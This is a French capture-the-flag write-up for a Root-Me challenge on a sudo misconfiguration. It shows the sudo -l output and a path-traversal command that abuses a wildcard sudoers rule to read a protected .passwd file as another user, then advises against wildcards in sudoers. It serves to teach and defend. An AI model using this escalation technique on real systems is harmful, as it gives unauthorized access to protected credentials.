# [Root-Me] App - Script — sudo - faiblesse de configuration

---

## 1. Reconnaissance

Tout d'abord nous allons lister les fichiers disponibles :

```bash
app-script-ch1@challenge02:~$ ls -la 
total 28
dr-xr-x---  4 app-script-ch1-cracked app-script-ch1         4096 déc.  10  2021 .
drwxr-xr-x 25 root                   root                   4096 sept.  5  2023 ..
dr-xr-x--x  2 app-script-ch1-cracked app-script-ch1-cracked 4096 déc.  10  2021 ch1cracked
-rw-r-----  1 root                   root                     42 déc.  10  2021 .git
dr-xr-x--x  2 app-script-ch1-cracked app-script-ch1         4096 déc.  10  2021 notes
-r--------  1 root                   root                    921 déc.  10  2021 ._perms
-rw-r-----  1 app-script-ch1         app-script-ch1          217 déc.  10  2021 readme.md

app-script-ch1@challenge02:~$ cat readme.md 
Vous devez réussir à lire le fichier .passwd situé dans le chemin suivant :
/challenge/app-script/ch1/ch1cracked/

```
Ici, trois utilisateurs se partagent les dossiers et fichiers du répértoire courant. app-script-ch1 (nous) ne peut lire que readme, app-script-ch1-cracked peut lire notes/ et ch1cracked/ et root le reste.

La première chose à faire va être de verifier ce qu'on peut utiliser avec sudo.

## 2. Analyse de la configuration sudoers

```bash
app-script-ch1@challenge02:~$ sudo -l
[sudo] Mot de passe de app-script-ch1 : 
Entrées Defaults correspondant pour app-script-ch1 sur challenge02 :
    env_reset, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
    !mail_always, !mail_badpass, !mail_no_host, !mail_no_perms, !mail_no_user

L'utilisateur app-script-ch1 peut utiliser les commandes suivantes sur challenge02 :
    (app-script-ch1-cracked) /bin/cat /challenge/app-script/ch1/notes/*
```

Point clé :
- `On peut utiliser /bin/cat /challenge/app-script/ch1/notes/* en tant que app-script-ch1-cracked (qui possède le dossier et ch1cracked)`
- `Le * permet de mettre tout ce que l'on veut à la place`


---

## 3. Exploitation

Le plan est clair, remplacer ce fameux joker * par le chemin que l'on souhaite lire (celui qui contient le flag)

```bash
app-script-ch1@challenge02:~$ sudo -u app-script-ch1-cracked /bin/cat /challenge/app-script/ch1/notes/../ch1cracked/.passwd
************** 
```

Explication :
- `Cela fonctionne car * est interprété comme tout et n'importe quoi`
- `Le chemin est donc bel est bien interprété comme /bin/cat /challenge/app-script/ch1/notes/*`

---

## 4. Solution

Eviter d'utiliser le joker * dans les configurations sudoers. C'est une trop grande porte d'entrée. Appliquer le principe du moindre privilège et ne donner accès qu'aux fichiers précis.

---
